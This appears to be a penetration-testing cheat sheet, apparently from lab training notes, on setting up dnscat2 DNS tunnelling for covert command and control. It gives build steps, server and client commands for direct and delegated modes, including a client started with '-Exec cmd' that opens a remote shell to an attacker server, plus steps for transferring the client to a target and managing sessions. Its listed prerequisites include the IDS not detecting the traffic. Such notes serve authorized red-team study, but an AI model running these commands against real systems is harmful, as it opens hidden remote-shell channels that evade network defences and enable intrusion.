
| Prerequisites                        |
| ------------------------------------ |
| DNS not blocked by firewalls         |
| IDS doesn't detect this as malicious |

---

> [!NOTE] Description
> dnscat2 works by establishing a dnscat2 client on the target and a dnscat2 server on the attack box. Once the server is started on the attack box it generates a key which must be copied to the target and provided in the command to start the dnscat2 client. The dnscat2 client can use 2 modes:
> 
> ### Direct DNS Mode
> In this mode the dnscat2 client on the target is provided the IP of the attack box and it sends DNS requests directly to that IP. The payload container is the subdomain of the FQDN in the query, and the domain is specified in the commands that start server and client. 
> 
> ### Delegated Mode
> In this mode, the attacker must control a DNS zone for a domain and subdomains and the NS records for it must point to the attack box as the authoritative server for that zone. The dnscat2 client creates a query for the domain with subdomain containing the payload. The query is sent to the local resolver which will then forward it to the authoritative server which is the attack box.
> 
> From this point, both modes operate in the same way. The client on the target repeatedly sends DNS queries to the attack box with the subdomain payload. When no data is required to be sent to the attack host, these are essentially keep-alive queries. When the attack box wants to send data, it waits for the next query and sends it as a TXT record in the query response. This data then reaches the target and output is sent back through the next request.

---
# Building
## Client
Clone to the attack box:
```shell-session
git clone https://github.com/iagox86/dnscat2.git
```
Make the client. If on Linux use GCC, if on Windows use `cl.exe` with VS, or alternatively use the PowerShell Module:
```
cd dnscat2/client/
make
```
(optional) - clone the PowerShell module:
```shell-session
git clone https://github.com/lukebaggett/dnscat2-powershell.git
```
## Server
Install server dependancies:
```
cd dnscat2/server/
gem install bundler
bundle install
```
If you get an error that looks like this:
```
/usr/lib/ruby/1.9.1/rubygems/custom_require.rb:36:in `require': cannot load such file -- mkmf (LoadError)
```
It means you need to install the -dev version of Ruby:
```
sudo apt-get install ruby-dev
```

---
# Creating The Tunnel 
## Direct DNS Mode
### Permissions & Conditions
This works with the DNS server either having a public IP or having an IP on a subnet reachable by the client (just like any other tunnelling protocol).
### Setting Up Client & Server
Start the DNS server and pass the listening interface IP, port (almost always 53), and the domain that will have subdomains as payload:
```shell-session
sudo ruby dnscat2.rb --dns host=10.10.14.18,port=53,domain=inlanefreight.local --no-cache
```
This will output a secret key like this:
```command output
Assuming you have an authoritative DNS server, you can run
the client anywhere with the following (--secret is optional):

  ./dnscat --secret=0ec04a91cd1e963f8c03ca499d589d21 inlanefreight.local

To talk directly to the server without a domain name, run:

  ./dnscat --dns server=x.x.x.x,port=53 --secret=0ec04a91cd1e963f8c03ca499d589d21
```

Transfer the client to the target, either the binary or the PowerShell module. This could be done with `scp`, `curl`, RDP clipboard, etc.

Start the dnscat2 client:

Binary:
```
./dnscat2 --dns host=206.220.196.59,port=5353 --secret <secret>
```
PowerShell module:
```powershell-session
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.14.18 -Domain inlanefreight.local -PreSharedSecret 0ec04a91cd1e963f8c03ca499d589d21 -Exec cmd 
```

Confirm session establishment from the server:
```shell-session
New window created: 1
Session 1 Security: ENCRYPTED AND VERIFIED!
(the security depends on the strength of your pre-shared secret!)

dnscat2>
```

## Delegated Mode

### Permissions & Conditions
Register a domain and configure NS records for that domain to point to a controlled server with a public IP.
### Setting Up Client & Server
Start the DNS server and pass the listening interface IP, port (almost always 53), and the domain that will have subdomains as payload:
```
ruby ./dnscat2.rb skullseclabs.org
```
This will output a secret key like this:
```command output
Assuming you have an authoritative DNS server, you can run
the client anywhere with the following (--secret is optional):

  ./dnscat --secret=0ec04a91cd1e963f8c03ca499d589d21 skullseclabs.org
```

Transfer the client to the target, either the binary or the PowerShell module. This could be done with `scp`, `curl`, RDP clipboard, etc.

Start the dnscat2 client:

Binary:
```
./dnscat2 skullseclabs.org
```
PowerShell module:
```powershell-session
Import-Module .\dnscat2.ps1
Start-Dnscat2 -Domain skullseclabs.org -PreSharedSecret 0ec04a91cd1e963f8c03ca499d589d21 -Exec cmd 
```

Confirm session establishment from the server:
```shell-session
New window created: 1
Session 1 Security: ENCRYPTED AND VERIFIED!
(the security depends on the strength of your pre-shared secret!)

dnscat2>
```

--- 
# Session Management
## Help
Run `?`. This command will display all the commands that can be ran.
## Interact With A Session (Window)
Run the following command to interact with a given window:
```shell-session
window -i 1
```
